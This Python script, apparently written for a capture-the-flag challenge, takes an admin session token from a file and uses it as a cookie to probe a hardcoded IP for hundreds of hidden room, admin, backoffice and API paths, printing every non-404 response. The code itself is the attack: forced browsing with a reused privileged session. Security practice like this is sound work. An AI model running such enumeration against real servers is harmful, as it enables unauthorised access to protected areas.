import sys,time,json,urllib.request,urllib.error
B="http://20.207.193.56:8796"
ADMIN=open('/home/thinh/ctf/bypassctf/scratch/72/admin_token.txt').read().strip()
paths=[]
for base in ["/room","/rooms","/decisions","/decision","/backoffice","/admin","/board","/boardroom","/warroom","/control-room","/situation-room","/command-center","/hq","/executive","/council","/chamber","/panel","/console","/vault","/sanctum","/api/room","/api/rooms","/api/decisions","/api/decision","/api/backoffice","/api/admin","/api/board","/api/v1/room","/api/v1/decisions","/api/v1/backoffice","/api/v1/admin","/internal/room","/internal/decisions","/internal/backoffice"]:
    for seg in ["1","0","2","decisions","backoffice","admin","boardroom","real","main","hq","room","default","current","live","open","active"]:
        paths.append(base+"/"+seg)
paths+=["/rooms","/api/rooms","/api/v1/rooms","/rooms/","/decisions/","/room/","/api/rooms/list","/room/list","/rooms/list","/api/rooms/decisions","/api/room/decisions","/api/backoffice/room","/api/backoffice/rooms","/api/admin/rooms","/api/admin/room/1","/api/backoffice/room/1","/room/decisions/1","/decisions/room/1","/backoffice/room/1","/backoffice/decisions/1"]
seen=set(); out=[]
for p in paths:
    if p not in seen: seen.add(p); out.append(p)
print("total",len(out),flush=True)
def get(p):
    req=urllib.request.Request(B+p, headers={"Cookie":"ct_session="+ADMIN})
    try:
        with urllib.request.urlopen(req, timeout=12) as r: return r.status, r.read(300)
    except urllib.error.HTTPError as e: return e.code, e.read(300)
    except Exception as e: return -1, str(e)[:80].encode()
for p in out:
    st,body=get(p)
    if st!=404 and b"404 Not Found" not in body and st!=-1:
        print("HIT",st,p,len(body),body[:200],flush=True)
    time.sleep(0.42)
print("DONE",len(out))
